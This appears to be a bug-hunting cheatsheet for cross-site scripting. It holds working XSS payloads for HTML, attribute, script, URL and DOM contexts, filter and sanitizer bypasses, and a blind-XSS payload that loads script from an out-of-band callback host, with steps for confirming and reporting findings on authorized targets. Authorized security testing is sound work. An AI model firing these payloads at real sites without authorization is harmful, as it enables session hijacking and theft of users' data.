<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# XSS payload cheatsheet

## When to use

Use this when user input reaches an HTML page, an attribute, a script block, or a DOM sink without effective output encoding. The signal is your marker appearing with angle brackets or quote-breaking characters intact in raw HTML, or a client-side sink reading a value you control. Stored fields that other users render outrank reflected parameters because one payload can reach many sessions.

## Contexts and signals

| Context | What to try | What proves it |
|---|---|---|
| HTML body | `<script>alert(CANARY)</script>` | tag survives unescaped and fires |
| Double-quoted attribute | `" onmouseover="alert(CANARY)` | quote breaks out and the handler reaches the DOM |
| Single-quoted attribute | `' onmouseover='alert(CANARY)` | same, with the matching quote |
| Inline JS string | `';alert(CANARY);//` | expression executes, not just echoes |
| URL or href | `javascript:alert(CANARY)` | scheme executes on activation |
| DOM sink | payload in `location.hash` or `location.search` | sink writes it to `innerHTML`, `document.write`, or `eval` |
| Stored or blind | `<script src=//x-tag.<collab>></script>` | OOB hit from a browser User-Agent |

## Canary

Use a distinctive 5 or 6 digit number such as 739182 and call `alert(739182)`; never use `alert(1)`, which matches sample text on many practice pages. Search the clean response for the number before sending the payload and pick another if it is already present. For blind sinks, give each field its own subdomain label (`x-bio`, `x-ua`) so a callback identifies the sink.

## Minimal payloads

| Family | Payload |
|---|---|
| Script tag | `<script>alert(739182)</script>` |
| Breakout plus image | `"><img src=x onerror=alert(739182)>` |
| SVG event | `<svg onload=alert(739182)>` |
| Attribute only | `" autofocus onfocus="alert(739182)` |
| JS string | `';alert(739182);//` |
| URL scheme | `javascript:alert(739182)` |
| Legacy AngularJS CSTI | `{{constructor.constructor('alert(739182)')()}}` |
| Markdown link | `[x](javascript:alert(739182))` |

## Encoding and bypasses

- Case and tag splitting: `<ScRiPt>` and `<scr<script>ipt>` where a single strip pass reassembles the tag.
- Entity encoding: `&#x61;lert(739182)` in JS, `&#106;avascript:` in an href.
- JS escapes: `alert(739182)`, `\x61lert(739182)`, or `eval(atob('<base64>'))`.
- Scheme wrappers: `data:text/html;base64,<base64>`, `java%0ascript:alert(739182)`, `javascript&colon;alert(739182)`.
- Attribute variants: unquoted `onerror=alert(739182)`, backtick delimiters, `onload`, `ontoggle`, `onfocus`.
- Sanitizer mXSS: `<math><style><img src=x onerror=alert(739182)></style></math>` and the `svg` plus `style` equivalent.
- SVG upload: an `image/svg+xml` response can run script and is often outside the page CSP.
- CSP: prefer JSONP gadgets or same-origin uploads when inline script is blocked; blocked execution is a CSP result, not proof of no injection.

## Confirmation

Execution in a current browser on the target origin is the proof. Show `document.domain`, the fired canary, and what the script can reach, such as cookies, a token in `localStorage`, or a same-origin API. For stored and blind XSS, require an OOB request from a browser User-Agent tied to the field you planted. Control: resend the request with the payload HTML-encoded (`&lt;script&gt;`) and confirm nothing executes.

## False positives and traps

- The marker appears as `&lt;script&gt;` or `&#x3C;`; that is correct output encoding, not XSS.
- The page already contains `alert(1)` or `alert('XSS')` as example text; only the unique canary counts.
- The payload is URL-encoded inside an HTML attribute; browsers do not decode `%22` there, so it never breaks out.
- Self-XSS executes only in your own session; it is reportable only with CSRF or another delivery vector.
- The input page stores the payload but the rendering page escapes it; check the sink page.
- CSP blocks the script; injection exists but impact does not until a bypass or gadget is proven.

## Write-back

```bash
hx coverage set --class <class> --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```

Use `--class xss` for this sheet. New endpoint: `hx op add --method GET --url '<URL>' --auth <identity>`. Confirmed Medium or above: `hx finding add --title ... --severity ... --class xss --asset ...` then `hx report new --finding <F-ID>`.

Authorized, in-scope targets only. Keep the proof minimal, do not bulk-extract data, and redact cookies, tokens, and third-party PII from evidence.
